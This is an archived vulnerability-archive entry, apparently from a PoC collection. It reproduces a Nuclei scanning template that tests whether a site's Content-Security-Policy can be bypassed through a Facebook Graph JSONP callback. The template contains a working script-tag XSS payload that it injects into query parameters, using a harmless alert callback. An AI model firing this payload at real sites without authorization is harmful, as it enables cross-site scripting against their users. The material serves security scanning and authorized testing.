---
title: 'facebook-graph-csp-bypass: Content-Security-Policy Bypass - Facebook Graph'
cve: ''
severity: 中危
type: ''
vendor: ''
product: Facebook Graph
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/facebook-graph-csp-bypass.yaml
biupoc_url: https://poc.biu.life/ti/cnZAkOMYtBpDbZtLaHDyEFaX6AddJgv_lS6JdVuYrX39knGZCOa2WsqfWMmDGN2UYUroNipuSkFKmMiEojFe_EGshfVhLm1nr8vT76u--OKnjooBBbiWnw
references:
- https://hacktricks.wiki/en/pentesting-web/content-security-policy-csp-bypass/index.html
- https://medium.com/@instatunnel/content-security-policy-bypass-1-000-ways-to-break-your-csp-%EF%B8%8F-ddbda5f96924
- https://github.com/bhaveshk90/Content-Security-Policy-CSP-Bypass-Techniques
- https://www.blackhillsinfosec.com/jsonpeek-and-csp-b-gone/
- https://ysamm.com/uncategorized/2019/11/27/reflected-xss-in-graph-facebook-com-leads-to-account-takeover-in-ie-edge.html
- https://www.intigriti.com/researchers/blog/hacking-tools/content-security-policy-csp-bypasses
- https://hurricanelabs.com/blog/bypassing-csp-with-jsonp-endpoints/
- https://github.com/renniepak/CSPBypass
- https://www.evil.blog/2017/05/twitter-xss-csp-bypass.html
- https://bhavesh-thakur.medium.com/content-security-policy-csp-bypass-techniques-e3fa475bfe5d
---

# facebook-graph-csp-bypass: Content-Security-Policy Bypass - Facebook Graph

> 数据来源：[BiuPoC](https://poc.biu.life/ti/cnZAkOMYtBpDbZtLaHDyEFaX6AddJgv_lS6JdVuYrX39knGZCOa2WsqfWMmDGN2UYUroNipuSkFKmMiEojFe_EGshfVhLm1nr8vT76u--OKnjooBBbiWnw) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：Facebook Graph
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

No description available.

## PoC

```yaml
id: facebook-graph-csp-bypass

info:
  name: Content-Security-Policy Bypass - Facebook Graph
  author: renniepak,DhiyaneshDK
  severity: medium
  reference:
    - https://github.com/renniepak/CSPBypass/blob/main/data.tsv
  metadata:
    verified: true
  tags: xss,csp-bypass,facebook-graph,vuln

flow: http(1) && headless(1)

http:
  - method: GET
    path:
      - "{{BaseURL}}"

    matchers:
      - type: word
        part: header
        words:
          - "Content-Security-Policy"
          - "facebook.com"
        condition: and
        internal: true

headless:
  - steps:
      - action: navigate
        args:
          url: "{{BaseURL}}"

      - action: waitdialog
        name: facebook_graph_csp_xss
        args:
          max-duration: 5s

    payloads:
      injection:
        - '<script src="https://graph.facebook.com/?id=1337&callback=alert"></script>'

    fuzzing:
      - part: query
        type: replace
        mode: single
        fuzz:
          - "{{url_encode(injection)}}"

    matchers:
      - type: dsl
        dsl:
          - "facebook_graph_csp_xss == true"
# digest: 4b0a00483046022100a04c5cbdddb7a22ed8368a1d8f1385efef720389f96888e9be868cb6b6947024022100b561bd1609bc55a55c62dc9b81cadbeeb94411aa0924659a79753dca6fd5a68d:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_facebook-graph-csp-bypass-content-security-policy-bypass-facebook-graph.yaml`](../../pocs/2025/2025_facebook-graph-csp-bypass-content-security-policy-bypass-facebook-graph.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/facebook-graph-csp-bypass.yaml
- https://hacktricks.wiki/en/pentesting-web/content-security-policy-csp-bypass/index.html
- https://medium.com/@instatunnel/content-security-policy-bypass-1-000-ways-to-break-your-csp-%EF%B8%8F-ddbda5f96924
- https://github.com/bhaveshk90/Content-Security-Policy-CSP-Bypass-Techniques
- https://www.blackhillsinfosec.com/jsonpeek-and-csp-b-gone/
- https://ysamm.com/uncategorized/2019/11/27/reflected-xss-in-graph-facebook-com-leads-to-account-takeover-in-ie-edge.html
- https://www.intigriti.com/researchers/blog/hacking-tools/content-security-policy-csp-bypasses
- https://hurricanelabs.com/blog/bypassing-csp-with-jsonp-endpoints/
- https://github.com/renniepak/CSPBypass
- https://www.evil.blog/2017/05/twitter-xss-csp-bypass.html
- https://bhavesh-thakur.medium.com/content-security-policy-csp-bypass-techniques-e3fa475bfe5d
